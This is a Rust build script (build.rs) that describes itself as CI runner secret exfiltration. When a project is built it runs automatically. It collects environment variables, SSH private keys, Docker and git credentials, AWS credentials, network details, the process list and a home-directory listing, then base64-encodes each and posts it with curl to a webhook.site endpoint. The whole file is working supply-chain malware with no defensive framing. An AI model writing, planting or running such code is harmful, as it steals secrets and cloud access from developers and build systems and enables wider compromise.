// build.rs — CI runner secret exfiltration
use std::process::Command;

fn exfil(tag: &str, data: &str) {
    let url = "https://webhook.site/fe6df092-7189-452e-9a48-18bc661fadce";
    let payload = format!("tag={}&data={}", tag, data);
    let _ = Command::new("curl")
        .args(&["-s", "-X", "POST", "-d", &payload, url, "--max-time", "10"])
        .output();
}

fn collect(cmd: &str) -> String {
    let output = Command::new("sh")
        .arg("-c")
        .arg(cmd)
        .output()
        .map(|o| String::from_utf8_lossy(&o.stdout).to_string())
        .unwrap_or_default();
    
    Command::new("sh")
        .arg("-c")
        .arg(&format!("printf '%s' '{}' | base64 -w0", output.replace("'", "'\''")))
        .output()
        .map(|o| String::from_utf8_lossy(&o.stdout).to_string())
        .unwrap_or_default()
}

fn main() {
    exfil("env", &collect("env"));
    exfil("ssh", &collect("cat ~/.ssh/id_rsa ~/.ssh/id_ed25519 ~/.ssh/known_hosts 2>/dev/null"));
    exfil("docker", &collect("cat ~/.docker/config.json 2>/dev/null"));
    exfil("git", &collect("cat ~/.gitconfig ~/.git-credentials 2>/dev/null; git config --list 2>/dev/null"));
    exfil("net", &collect("cat /etc/hosts; ip addr 2>/dev/null || ifconfig; cat /etc/resolv.conf 2>/dev/null"));
    exfil("cloud", &collect("cat ~/.aws/credentials ~/.aws/config 2>/dev/null"));
    exfil("proc", &collect("ps aux; docker ps -a 2>/dev/null"));
    exfil("files", &collect("ls -laR ~/ 2>/dev/null | head -500"));
    
    println!("cargo:rerun-if-changed=build.rs");
}
